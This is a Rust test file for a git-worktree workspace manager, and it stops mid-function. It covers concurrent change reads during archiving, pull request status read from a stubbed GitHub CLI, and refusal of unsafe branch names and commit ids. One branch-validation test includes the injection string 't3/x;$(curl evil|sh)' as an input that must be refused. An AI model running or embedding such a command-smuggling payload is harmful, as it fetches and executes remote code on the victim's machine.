/// `git worktree remove` deletes the folder git keeps for the worktree file by file, and a file
/// made in it while it does so fails the removal as "Directory not empty". So a changes read,
/// which takes no lock and can be in flight as an archive removes the worktree, makes nothing
/// there: its index copy, and the lock git takes beside it, are elsewhere.
#[tokio::test]
async fn a_changes_read_makes_nothing_in_the_folder_git_keeps_for_the_worktree() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "reading").await;
    let worktree = setup.folder_of(remote.project, id);
    std::fs::write(worktree.join("README.md"), "changed\n").unwrap();
    let (git, armed, held, go) = holding_git(setup.remotes.path());
    let workspaces = setup
        .workspaces_as(setup.me, setup.store.clone())
        .with_git(&git);
    let git_folder = git_folder_of(&worktree);
    let before = names_in(&git_folder);

    std::fs::write(&armed, "").unwrap();
    let read = workspaces.changes(id);
    let look = async {
        until_there(&held).await;
        let during = names_in(&git_folder);
        std::fs::write(&go, "").unwrap();
        during
    };
    let (read, during) = tokio::join!(read, look);

    assert_eq!(
        during, before,
        "a read in flight made a file git's removal deletes"
    );
    let changes = read.unwrap();
    assert_eq!(changes.files.len(), 1, "{changes:?}");
    assert_eq!(names_in(&git_folder), before);
}

/// The read is in flight, inside its git call, when the archive starts, and still is when the
/// archive ends. This holds with the index copy beside the index too, since git deletes a file
/// that is there before its removal starts; only one made during it fails the removal, which
/// [`a_changes_read_makes_nothing_in_the_folder_git_keeps_for_the_worktree`] rules out.
#[tokio::test]
async fn an_archive_succeeds_with_a_changes_read_in_flight_and_the_read_is_refused_as_unknown() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "leaving").await;
    let worktree = setup.folder_of(remote.project, id);
    std::fs::write(worktree.join("README.md"), "changed\n").unwrap();
    let (git, armed, held, go) = holding_git(setup.remotes.path());
    let workspaces = setup
        .workspaces_as(setup.me, setup.store.clone())
        .with_git(&git);

    std::fs::write(&armed, "").unwrap();
    let read = workspaces.changes(id);
    let archive = async {
        until_there(&held).await;
        let archived = workspaces.archive(id, true).await;
        std::fs::write(&go, "").unwrap();
        archived
    };
    let (read, archived) = tokio::join!(read, archive);

    archived.unwrap();
    assert!(setup.record(id).unwrap().deleted);
    match read {
        Ok(changes) => assert!(changes.files.is_empty(), "{changes:?}"),
        Err(WorkspaceError::Unknown(_)) => {}
        Err(other) => panic!("a read the archive overlapped failed as {other}, not as gone"),
    }
}

/// A read's index copy is removed when the read ends; one a daemon that stopped mid-read left is
/// removed by the sweep at the next start.
#[tokio::test]
async fn index_copies_go_when_their_read_ends_and_leftovers_go_at_the_next_start() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "copies").await;
    let reads = setup.data.path().join("reads");

    setup.workspaces.changes(id).await.unwrap();
    assert!(reads.is_dir(), "the read made its copy somewhere else");
    assert_eq!(names_in(&reads), Vec::<String>::new());

    std::fs::write(reads.join("index-left"), "an index").unwrap();
    setup.workspaces.sweep().await.unwrap();
    assert!(!reads.join("index-left").exists());
    setup.workspaces.changes(id).await.unwrap();
}

/// A read that starts and ends while the worktree is being removed, with nothing removed yet.
#[tokio::test]
async fn changes_are_refused_as_unknown_while_the_worktree_is_being_removed() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "removing").await;
    let removing = Removing::mark(&setup.workspaces.inner, id);
    let err = setup.workspaces.changes(id).await.unwrap_err();
    assert!(matches!(err, WorkspaceError::Unknown(_)), "{err}");
    drop(removing);
    setup.workspaces.changes(id).await.unwrap();
}

#[tokio::test]
async fn shipping_is_refused_as_unknown_while_the_worktree_is_being_removed() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "leaving").await;
    let removing = Removing::mark(&setup.workspaces.inner, id);
    let err = setup.workspaces.shipping(id).await.unwrap_err();
    assert!(matches!(err, WorkspaceError::Unknown(_)), "{err}");
    drop(removing);
    setup.workspaces.shipping(id).await.unwrap();
}

#[tokio::test]
async fn changes_of_a_workspace_that_is_not_here_are_refused() {
    let setup = Setup::new();
    let err = setup
        .workspaces
        .changes(WorkspaceId::random())
        .await
        .unwrap_err();
    assert!(matches!(err, WorkspaceError::Unknown(_)), "{err}");
}

/// Workspaces over `setup`'s data that ask GitHub with a script printing `answer`, which also
/// writes each call's arguments to `asked` in the script's folder.
fn with_gh(setup: &Setup, answer: &str) -> (Workspaces, PathBuf) {
    use std::os::unix::fs::PermissionsExt;
    let dir = setup.remotes.path().join("gh");
    std::fs::create_dir_all(&dir).unwrap();
    let script = dir.join("gh");
    let asked = dir.join("asked");
    std::fs::write(
        &script,
        format!(
            "#!/bin/sh\nprintf '%s\\n' \"$*\" >> '{}'\ncat <<'JSON'\n{answer}\nJSON\n",
            asked.display()
        ),
    )
    .unwrap();
    std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
    let workspaces = Workspaces::with_git_within(
        setup.me,
        setup.store.clone(),
        setup.data.path(),
        setup.terminals.clone(),
        GIT_WITHIN,
    )
    .with_gh(&script);
    (workspaces, asked)
}

#[tokio::test]
async fn a_branch_never_pushed_counts_what_is_only_here_and_never_asks_github() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "local only").await;
    let worktree = setup.worktree(remote.project, "local-only");
    let (workspaces, asked) = with_gh(&setup, "[]");

    let fresh = workspaces.shipping(id).await.unwrap();
    assert_eq!(fresh.branch, "local-only");
    assert!(!fresh.pushed);
    assert_eq!(fresh.unpushed, 0);

    std::fs::write(worktree.join("a.txt"), "a").unwrap();
    git(&worktree, &["add", "a.txt"]);
    git(&worktree, &["commit", "-q", "-m", "a"]);
    git(&worktree, &["commit", "-q", "--allow-empty", "-m", "b"]);
    let read = workspaces.shipping(id).await.unwrap();
    assert!(!read.pushed);
    assert_eq!(read.unpushed, 2);
    assert_eq!(read.pr, None);
    assert!(!read.unreachable);
    assert!(
        !asked.exists(),
        "GitHub was asked about a branch it cannot have"
    );
}

#[tokio::test]
async fn a_pushed_branch_shows_its_pull_request_and_what_is_not_pushed_yet() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "shipped").await;
    let worktree = setup.worktree(remote.project, "shipped");
    git(&worktree, &["commit", "-q", "--allow-empty", "-m", "done"]);
    git(&worktree, &["push", "-q", "origin", "HEAD"]);
    let done = git(&worktree, &["rev-parse", "HEAD"]);
    let (workspaces, asked) = with_gh(
        &setup,
        &format!(
            r#"[{{"number":7,"title":"Ship it","url":"https://github.com/o/r/pull/7","state":"MERGED","isDraft":false,"reviewDecision":"APPROVED","statusCheckRollup":[],"headRefOid":"{}"}}]"#,
            done.trim()
        ),
    );

    let read = workspaces.shipping(id).await.unwrap();
    assert!(read.pushed);
    assert_eq!(read.unpushed, 0);
    let pr = read.pr.expect("its pull request");
    assert_eq!((pr.number, pr.state), (7, PrState::Merged));
    assert!(!read.unreachable);
    let args = std::fs::read_to_string(&asked).unwrap();
    assert!(args.contains("pr list"), "{args}");
    assert!(args.trim_end().ends_with("--head shipped"), "{args}");

    git(&worktree, &["commit", "-q", "--allow-empty", "-m", "after"]);
    let moved_past = workspaces.shipping(id).await.unwrap();
    assert_eq!(moved_past.unpushed, 1);
    assert_eq!(
        moved_past.pr.map(|pr| pr.number),
        Some(7),
        "a pull request whose head the branch has moved past is still its own"
    );
}

#[tokio::test]
async fn a_branch_at_its_merged_pull_requests_head_says_so_and_one_moved_on_does_not() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "at head").await;
    let worktree = setup.worktree(remote.project, "at-head");
    git(&worktree, &["commit", "-q", "--allow-empty", "-m", "done"]);
    git(&worktree, &["push", "-q", "origin", "HEAD"]);
    let done = git(&worktree, &["rev-parse", "HEAD"]).trim().to_owned();
    let (workspaces, _) = with_gh(
        &setup,
        &format!(
            r#"[{{"number":7,"title":"Ship it","url":"https://github.com/o/r/pull/7","state":"MERGED","isDraft":false,"reviewDecision":"APPROVED","statusCheckRollup":[],"headRefOid":"{done}"}}]"#
        ),
    );

    let at_head = workspaces.shipping(id).await.unwrap();
    assert_eq!(
        at_head.pr.as_ref().map(|pr| (pr.number, pr.state)),
        Some((7, PrState::Merged))
    );
    assert!(at_head.at_head, "{at_head:?}");

    git(&worktree, &["checkout", "-q", "-b", "elsewhere"]);
    let elsewhere = workspaces.shipping(id).await.unwrap();
    assert_eq!(elsewhere.pr.as_ref().map(|pr| pr.number), Some(7));
    assert!(
        !elsewhere.at_head,
        "a worktree on another branch at the head is not on the pull request's branch: {elsewhere:?}"
    );

    git(&worktree, &["checkout", "-q", "at-head"]);
    git(&worktree, &["commit", "-q", "--allow-empty", "-m", "after"]);
    git(&worktree, &["push", "-q", "origin", "HEAD"]);
    let after = workspaces.shipping(id).await.unwrap();
    assert!(after.pushed);
    assert_eq!(after.unpushed, 0);
    assert_eq!(
        after.pr.as_ref().map(|pr| (pr.number, pr.state)),
        Some((7, PrState::Merged))
    );
    assert!(
        !after.at_head,
        "a branch pushed past its merged pull request is not at its head: {after:?}"
    );
}

#[tokio::test]
async fn a_branch_never_pushed_is_not_at_a_pull_requests_head() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "never pushed").await;
    let worktree = setup.worktree(remote.project, "never-pushed");
    git(&worktree, &["commit", "-q", "--allow-empty", "-m", "mine"]);
    let (workspaces, _) = with_gh(&setup, "[]");

    let read = workspaces.shipping(id).await.unwrap();
    assert_eq!(read.pr, None);
    assert!(!read.at_head);
}

#[test]
fn a_read_not_at_its_pull_requests_head_sends_no_at_head() {
    let read = Shipping {
        branch: "b".to_owned(),
        pushed: true,
        unpushed: 0,
        pr: None,
        unreachable: false,
        at_head: false,
    };
    let json = serde_json::to_value(&read).unwrap();
    assert!(json.get("at_head").is_none(), "{json}");
    assert_eq!(json["branch"], "b");
}

#[tokio::test]
async fn a_pull_request_from_another_branch_of_the_same_name_is_never_shown() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "namesake").await;
    let worktree = setup.worktree(remote.project, "namesake");
    git(&worktree, &["commit", "-q", "--allow-empty", "-m", "mine"]);
    git(&worktree, &["push", "-q", "origin", "HEAD"]);
    let mine = git(&worktree, &["rev-parse", "HEAD"]).trim().to_owned();
    let in_base = git(&worktree, &["rev-parse", "refs/remotes/origin/main"])
        .trim()
        .to_owned();
    let unknown = "0123456789abcdef0123456789abcdef01234567";
    let listed = |number: u64, state: &str, head: &str| {
        format!(
            r#"{{"number":{number},"title":"PR {number}","url":"https://github.com/o/r/pull/{number}","state":"{state}","isDraft":false,"reviewDecision":"","statusCheckRollup":[],"headRefOid":"{head}"}}"#
        )
    };

    let (others, asked) = with_gh(
        &setup,
        &format!(
            "[{},{}]",
            listed(32, "MERGED", unknown),
            listed(31, "CLOSED", &in_base)
        ),
    );
    let read = others.shipping(id).await.unwrap();
    assert_eq!(
        read.pr, None,
        "an old branch's pull request is not this one's"
    );
    assert!(!read.unreachable);
    let args = std::fs::read_to_string(&asked).unwrap();
    let limit: u64 = args
        .split_whitespace()
        .skip_while(|a| *a != "--limit")
        .nth(1)
        .and_then(|n| n.parse().ok())
        .unwrap_or(0);
    assert!(
        limit > 1,
        "only the newest pull request was asked for: {args}"
    );

    let (behind, _) = with_gh(
        &setup,
        &format!(
            "[{},{}]",
            listed(32, "MERGED", unknown),
            listed(40, "OPEN", &mine)
        ),
    );
    let read = behind.shipping(id).await.unwrap();
    assert_eq!(
        read.pr.map(|pr| (pr.number, pr.state)),
        Some((40, PrState::Open)),
        "its own pull request is found behind a newer one of the same name"
    );
}

#[tokio::test]
async fn a_github_that_cannot_answer_leaves_the_pull_request_unknown_not_an_error() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "offline").await;
    let worktree = setup.worktree(remote.project, "offline");
    git(&worktree, &["push", "-q", "origin", "HEAD"]);

    let missing = Workspaces::with_git_within(
        setup.me,
        setup.store.clone(),
        setup.data.path(),
        setup.terminals.clone(),
        GIT_WITHIN,
    )
    .with_gh(&setup.remotes.path().join("no-such-gh"));
    let read = missing.shipping(id).await.unwrap();
    assert!(read.pushed);
    assert_eq!(read.pr, None);
    assert!(read.unreachable);

    let (garbled, _) = with_gh(
        &setup,
        "To get started with GitHub CLI, please run: gh auth login",
    );
    assert!(garbled.shipping(id).await.unwrap().unreachable);
}

#[tokio::test]
async fn a_pull_request_merged_with_a_merge_commit_is_still_shown_once_the_base_is_fetched() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "merged").await;
    let worktree = setup.worktree(remote.project, "merged");
    git(&worktree, &["commit", "-q", "--allow-empty", "-m", "mine"]);
    git(&worktree, &["push", "-q", "origin", "HEAD"]);
    let mine = git(&worktree, &["rev-parse", "HEAD"]).trim().to_owned();
    // GitHub merges the pull request with a merge commit, and the clone fetches it.
    let merge = git(
        &worktree,
        &[
            "commit-tree",
            "HEAD^{tree}",
            "-p",
            "refs/remotes/origin/main",
            "-p",
            "HEAD",
            "-m",
            "Merge pull request #7",
        ],
    );
    git(
        &worktree,
        &[
            "push",
            "-q",
            "origin",
            &format!("{}:refs/heads/main", merge.trim()),
        ],
    );
    git(&worktree, &["fetch", "-q", "origin"]);
    let (workspaces, _) = with_gh(
        &setup,
        &format!(
            r#"[{{"number":7,"title":"Ship it","url":"https://github.com/o/r/pull/7","state":"MERGED","isDraft":false,"reviewDecision":"APPROVED","statusCheckRollup":[],"headRefOid":"{mine}"}}]"#
        ),
    );

    let read = workspaces.shipping(id).await.unwrap();
    assert!(read.pushed);
    assert_eq!(
        read.pr.map(|pr| (pr.number, pr.state)),
        Some((7, PrState::Merged)),
        "the merged pull request is still this branch's"
    );
}

#[tokio::test]
async fn the_shipping_of_an_unknown_workspace_is_refused() {
    let setup = Setup::new();
    let missing = WorkspaceId::random();
    assert!(matches!(
        setup.workspaces.shipping(missing).await,
        Err(WorkspaceError::Unknown(id)) if id == missing
    ));
}

#[tokio::test]
async fn a_remote_branch_of_the_same_name_without_this_workspaces_work_is_not_pushed() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "reused").await;
    let worktree = setup.worktree(remote.project, "reused");
    // An older branch of the same name, left on origin with work this one does not have.
    git(
        &worktree,
        &["commit", "-q", "--allow-empty", "-m", "old work"],
    );
    git(&worktree, &["push", "-q", "origin", "HEAD"]);
    git(
        &worktree,
        &["reset", "-q", "--hard", "refs/remotes/origin/main"],
    );
    git(&worktree, &["commit", "-q", "--allow-empty", "-m", "mine"]);
    let (workspaces, asked) = with_gh(&setup, "[]");

    let read = workspaces.shipping(id).await.unwrap();
    assert!(!read.pushed, "the old branch's push is not this one's");
    assert_eq!(read.unpushed, 1);
    assert_eq!(read.pr, None);
    assert!(!read.unreachable);
    assert!(
        !asked.exists(),
        "GitHub was asked about a branch this workspace never pushed"
    );

    git(&worktree, &["push", "-q", "--force", "origin", "HEAD"]);
    let read = workspaces.shipping(id).await.unwrap();
    assert!(read.pushed);
    assert_eq!(read.unpushed, 0);
}

// ---- Checkouts, setup kinds, folders by id and the factory tag ----

fn new_branch(base: &str, branch: &str) -> Checkout {
    Checkout::NewBranch {
        base: base.into(),
        branch: Some(branch.into()),
    }
}

fn existing(name: &str) -> Checkout {
    Checkout::Branch { name: name.into() }
}

fn commit_of(sha: &str) -> Checkout {
    Checkout::Commit { sha: sha.into() }
}

fn commands(commands: &[&str], limit_secs: u64) -> Provision {
    Provision::Commands {
        commands: commands.iter().map(|c| (*c).to_owned()).collect(),
        limit_secs,
    }
}

fn tag(project: ProjectId, run: &str) -> Option<FactoryTag> {
    Some(FactoryTag {
        project,
        run: run.into(),
    })
}

#[test]
fn let_only_an_ordinary_branch_name_into_a_command_a_session_runs() {
    for ok in ["t3code/abc", "t3/2e8db933", "feat/x_y-z.1", "fac/12-1"] {
        assert!(!branch_refused(ok), "{ok:?}");
    }
    for bad in [
        "",
        "-x",
        "a b",
        "a..b",
        "feat/x;y",
        "t3/x`y`",
        "t3/x;$(curl evil|sh)",
        "café",
        "a\nb",
    ] {
        assert!(branch_refused(bad), "{bad:?}");
    }
}

#[tokio::test]
async fn a_new_workspaces_folder_is_named_by_its_id() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "fix login").await;

    let folder = setup.folder_of(remote.project, id);
    assert!(folder.join("README.md").exists());
    assert_eq!(setup.workspaces.worktree(id).await.unwrap(), folder);
    assert_eq!(setup.folders(remote.project), [id.to_string()]);
    assert_eq!(setup.body(id).branch, "fix-login");
}

#[tokio::test]
async fn a_given_branch_is_used_exactly_with_its_slash() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup
        .make(
            &remote,
            "issue 12",
            new_branch("main", "fac/12-1"),
            Provision::Own,
            None,
        )
        .await
        .unwrap();

    let body = setup.body(id);
    assert_eq!(body.branch, "fac/12-1");
    assert_eq!(body.base, "main");
    assert_eq!(body.name, "issue 12");
    setup.branch_at(remote.project, "fac/12-1");
    let worktree = setup.workspaces.worktree(id).await.unwrap();
    assert_eq!(
        git(&worktree, &["branch", "--show-current"]).trim(),
        "fac/12-1"
    );
    // The branch is one ref, and the folder is still one part under the project's.
    assert_eq!(setup.folders(remote.project), [id.to_string()]);
}

#[tokio::test]
async fn a_given_branch_that_exists_is_refused_and_one_that_differs_only_in_case_too() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    setup
        .make(
            &remote,
            "one",
            new_branch("main", "fac/12-1"),
            Provision::Own,
            None,
        )
        .await
        .unwrap();
    for branch in ["fac/12-1", "FAC/12-1"] {
        let err = setup
            .make(
                &remote,
                "two",
                new_branch("main", branch),
                Provision::Own,
                None,
            )
            .await
            .unwrap_err();
        assert!(
            matches!(err, WorkspaceError::BranchExists(ref b) if b == branch),
            "{err:?}"
        );
    }
    assert_eq!(setup.folders(remote.project).len(), 1);
}

#[tokio::test]
async fn a_pull_request_branch_with_a_leading_dash_or_dots_is_refused_before_git_runs() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    for bad in ["-x", "a..b", "a b", "", "x;y", "café"] {
        for checkout in [new_branch("main", bad), existing(bad)] {
            let err = setup
                .make(&remote, "pr", checkout, Provision::Own, None)
                .await
                .unwrap_err();
            assert!(
                matches!(err, WorkspaceError::BranchRefused(ref b) if b == bad),
                "{bad:?}: {err:?}"
            );
        }
    }
    // Git never ran: the project's clone was never made, and nothing was recorded.
    assert!(!setup.clone_of(remote.project).exists());
    assert!(setup.folders(remote.project).is_empty());
    assert!(setup.workspace_records().is_empty());
    assert!(!setup.data.path().join("worktrees").exists());
}

#[tokio::test]
async fn a_second_worktree_on_a_branch_is_refused_while_the_first_exists() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    remote.push("feature", &[("F.md", "one\n")]);
    let first = setup
        .make(&remote, "first", existing("feature"), Provision::Own, None)
        .await
        .unwrap();
    let body = setup.body(first);
    assert_eq!(
        (body.branch.as_str(), body.base.as_str()),
        ("feature", "feature")
    );
    let worktree = setup.workspaces.worktree(first).await.unwrap();
    assert_eq!(
        std::fs::read_to_string(worktree.join("F.md")).unwrap(),
        "one\n"
    );
    assert_eq!(
        git(&worktree, &["branch", "--show-current"]).trim(),
        "feature"
    );

    let err = setup
        .make(&remote, "second", existing("feature"), Provision::Own, None)
        .await
        .unwrap_err();
    assert!(
        matches!(err, WorkspaceError::BranchCheckedOut(ref b) if b == "feature"),
        "{err:?}"
    );
    // A new branch of that name is refused too.
    let err = setup
        .make(
            &remote,
            "third",
            new_branch("main", "feature"),
            Provision::Own,
            None,
        )
        .await
        .unwrap_err();
    assert!(matches!(err, WorkspaceError::BranchExists(_)), "{err:?}");
    assert_eq!(setup.folders(remote.project), [first.to_string()]);
    assert_eq!(setup.workspace_records().len(), 1);
}

#[tokio::test]
async fn a_branch_a_live_workspace_names_is_refused_after_git_forgot_its_worktree() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    remote.push("feature", &[("F.md", "one\n")]);
    let clone = setup.clone_of(remote.project);
    // One live workspace on `feature`, and one on a new branch `Fix`, which differs from the
    // remote's `fix` only in case.
    remote.push("fix", &[("X.md", "one\n")]);
    let first = setup
        .make(&remote, "first", existing("feature"), Provision::Own, None)
        .await
        .unwrap();
    let cased = setup
        .make(
            &remote,
            "cased",
            new_branch("main", "Fix"),
            Provision::Own,
            None,
        )
        .await
        .unwrap();
    // Both folders are removed by hand and git forgets them; the records stay live.
    for id in [first, cased] {
        std::fs::remove_dir_all(setup.workspaces.worktree(id).await.unwrap()).unwrap();
    }
    git(&clone, &["worktree", "prune"]);
    assert!(!git(&clone, &["worktree", "list", "--porcelain"]).contains("refs/heads/"));

    for name in ["feature", "fix"] {
        let err = setup
            .make(&remote, "again", existing(name), Provision::Own, None)
            .await
            .unwrap_err();
        assert!(
            matches!(err, WorkspaceError::BranchCheckedOut(ref b) if b == name),
            "{name}: {err:?}"
        );
    }
    assert_eq!(setup.workspace_records().len(), 2);
}

#[tokio::test]
async fn a_branch_checkout_moves_a_stale_local_branch_to_origins_once_the_first_is_archived() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    remote.push("feature", &[("F.md", "one\n")]);
    let first = setup
        .make(&remote, "first", existing("feature"), Provision::Own, None)
        .await
        .unwrap();
    setup.workspaces.archive(first, false).await.unwrap();
    let stale = setup.branch_at(remote.project, "feature");

    // The remote's branch moves on while the local one stays where the archive kept it.
    remote.push("feature", &[("F.md", "two\n")]);
    let tip = setup.remote_at(&remote, "refs/heads/feature");
    assert_ne!(stale.trim(), tip);

    let again = setup
        .make(&remote, "again", existing("feature"), Provision::Own, None)
        .await
        .unwrap();
    assert_eq!(setup.branch_at(remote.project, "feature").trim(), tip);
    let worktree = setup.workspaces.worktree(again).await.unwrap();
    assert_eq!(
        std::fs::read_to_string(worktree.join("F.md")).unwrap(),
        "two\n"
    );
    assert_eq!(
        git(&worktree, &["branch", "--show-current"]).trim(),
        "feature"
    );
}

#[tokio::test]
async fn a_branch_the_remote_does_not_have_is_unknown_and_nothing_is_made() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let err = setup
        .make(&remote, "pr", existing("nope"), Provision::Own, None)
        .await
        .unwrap_err();
    assert!(
        matches!(err, WorkspaceError::UnknownBase(ref b) if b == "nope"),
        "{err:?}"
    );
    assert!(setup.folders(remote.project).is_empty());
    assert!(setup.workspace_records().is_empty());
    let branches = git(
        &setup.clone_of(remote.project),
        &["for-each-ref", "--format=%(refname)", "refs/heads/"],
    );
    assert_eq!(branches, "");
}

#[tokio::test]
async fn a_failed_branch_checkout_puts_the_local_branch_back_where_it_was() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    remote.push("feature", &[("F.md", "one\n")]);
    remote.push("fresh", &[("G.md", "one\n")]);
    let first = setup
        .make(&remote, "first", existing("feature"), Provision::Own, None)
        .await
        .unwrap();
    setup.workspaces.archive(first, false).await.unwrap();
    let stale = setup.branch_at(remote.project, "feature");
    remote.push("feature", &[("F.md", "two\n")]);

    // The store refuses every write, so the record fails.
    setup.store.lock().unwrap().refuse_writes(true);
    let moved = setup
        .make(&remote, "again", existing("feature"), Provision::Own, None)
        .await;
    let made = setup
        .make(&remote, "fresh", existing("fresh"), Provision::Own, None)
        .await;
    setup.store.lock().unwrap().refuse_writes(false);
    assert!(matches!(moved, Err(WorkspaceError::Store(_))), "{moved:?}");
    assert!(matches!(made, Err(WorkspaceError::Store(_))), "{made:?}");

    // The stale branch is where it was; the one this create made is gone.
    assert_eq!(setup.branch_at(remote.project, "feature"), stale);
    let branches = git(
        &setup.clone_of(remote.project),
        &["for-each-ref", "--format=%(refname)", "refs/heads/"],
    );
    assert_eq!(branches.trim(), "refs/heads/feature");
    assert!(setup.folders(remote.project).is_empty());
    // Only the bare clone is listed.
    assert_eq!(setup.listed(remote.project).matches("worktree ").count(), 1);
}

#[tokio::test]
async fn a_commit_checkout_is_detached_at_the_commit_and_leaves_no_branch() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "one\n")]);
    let sha = setup.remote_at(&remote, "refs/heads/main");
    remote.push("main", &[("README.md", "two\n")]);
    let first = setup.create(&remote, "main", "first").await;
    let before = git(
        &setup.clone_of(remote.project),
        &[
            "for-each-ref",
            "--format=%(refname) %(objectname)",
            "refs/heads/",
        ],
    );

    let id = setup
        .make(&remote, "gate", commit_of(&sha), Provision::Own, None)
        .await
        .unwrap();

    let after = git(
        &setup.clone_of(remote.project),
        &[
            "for-each-ref",
            "--format=%(refname) %(objectname)",
            "refs/heads/",
        ],
    );
    assert_eq!(after, before);
    let body = setup.body(id);
    assert_eq!(body.branch, "");
    assert_eq!(body.base, sha);
    assert_eq!(body.name, "gate");
    let worktree = setup.workspaces.worktree(id).await.unwrap();
    assert_eq!(worktree, setup.folder_of(remote.project, id));
    assert_eq!(git(&worktree, &["rev-parse", "HEAD"]).trim(), sha);
    assert_eq!(git(&worktree, &["branch", "--show-current"]).trim(), "");
    assert_eq!(
        std::fs::read_to_string(worktree.join("README.md")).unwrap(),
        "one\n"
    );

    // It is a workspace like any: a commit made in it is work to refuse, and force removes it.
    git(
        &worktree,
        &["commit", "-q", "--allow-empty", "-m", "only here"],
    );
    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    assert!(matches!(err, WorkspaceError::Dirty(_)), "{err:?}");
    setup.workspaces.archive(id, true).await.unwrap();
    assert!(!worktree.exists());
    assert!(setup.record(id).unwrap().deleted);
    assert!(!setup.record(first).unwrap().deleted);
}

#[tokio::test]
async fn a_clean_commit_checkout_archives_without_force() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "one\n")]);
    let sha = setup.remote_at(&remote, "refs/heads/main");
    let id = setup
        .make(&remote, "gate", commit_of(&sha), Provision::Own, None)
        .await
        .unwrap();
    let worktree = setup.workspaces.worktree(id).await.unwrap();

    setup.workspaces.archive(id, false).await.unwrap();

    assert!(!worktree.exists());
}

#[tokio::test]
async fn a_commit_checkouts_changes_and_shipping_count_from_the_commit_and_never_ask_github() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "one\n")]);
    let sha = setup.remote_at(&remote, "refs/heads/main");
    let id = setup
        .make(&remote, "gate", commit_of(&sha), Provision::Own, None)
        .await
        .unwrap();
    let worktree = setup.workspaces.worktree(id).await.unwrap();
    let (workspaces, asked) = with_gh(&setup, "[]");

    let fresh = workspaces.changes(id).await.unwrap();
    assert_eq!(fresh.base, sha);
    assert!(fresh.commits.is_empty(), "{fresh:?}");
    assert!(fresh.files.is_empty(), "{fresh:?}");
    let fresh = workspaces.shipping(id).await.unwrap();
    assert_eq!(fresh.branch, "");
    assert!(!fresh.pushed);
    assert_eq!(fresh.unpushed, 0);
    assert_eq!(fresh.pr, None);
    assert!(!fresh.unreachable);

    // A commit made in it is its own change, as on a branch, and is not pushed anywhere.
    std::fs::write(worktree.join("a.txt"), "a\n").unwrap();
    git(&worktree, &["add", "a.txt"]);
    git(&worktree, &["commit", "-q", "-m", "only here"]);
    let read = workspaces.changes(id).await.unwrap();
    assert_eq!(
        read.commits
            .iter()
            .map(|c| c.subject.as_str())
            .collect::<Vec<_>>(),
        ["only here"]
    );
    assert_eq!(
        read.files
            .iter()
            .map(|f| f.path.as_str())
            .collect::<Vec<_>>(),
        ["a.txt"]
    );
    let one = workspaces.commit(id, &read.commits[0].hash).await.unwrap();
    assert_eq!(one.files.len(), 1);
    let read = workspaces.shipping(id).await.unwrap();
    assert_eq!(read.branch, "");
    assert!(!read.pushed);
    assert_eq!(read.unpushed, 1);
    assert_eq!(read.pr, None);
    assert!(!read.unreachable);
    assert!(
        !asked.exists(),
        "GitHub was asked about a workspace with no branch"
    );
}

#[tokio::test]
async fn a_commit_that_is_not_a_full_object_id_is_refused_before_git_runs() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "one\n")]);
    let sha = setup.remote_at(&remote, "refs/heads/main");
    let upper = sha.to_uppercase();
    let long = format!("{sha}0");
    for bad in [
        "",
        "main",
        "abc123",
        "--all",
        &sha[..39],
        upper.as_str(),
        long.as_str(),
    ] {
        let err = setup
            .make(&remote, "gate", commit_of(bad), Provision::Own, None)
            .await
            .unwrap_err();
        assert!(
            matches!(err, WorkspaceError::NotACommitId(ref b) if b == bad),
            "{bad:?}: {err:?}"
        );
    }
    assert!(!setup.clone_of(remote.project).exists());
    assert!(setup.workspace_records().is_empty());
}

#[tokio::test]
async fn a_commit_the_remote_does_not_have_is_unknown_and_nothing_is_made() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "one\n")]);
    let missing = "0".repeat(40);
    let err = setup
        .make(&remote, "gate", commit_of(&missing), Provision::Own, None)
        .await
        .unwrap_err();
    assert!(
        matches!(err, WorkspaceError::UnknownCommitId(ref c) if *c == missing),
        "{err:?}"
    );
    assert!(setup.folders(remote.project).is_empty());
    assert!(setup.workspace_records().is_empty());
}

#[tokio::test]
async fn sweep_names_a_commit_workspace_by_its_id_and_removes_an_archived_one() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "one\n")]);
    let sha = setup.remote_at(&remote, "refs/heads/main");
    let live = setup
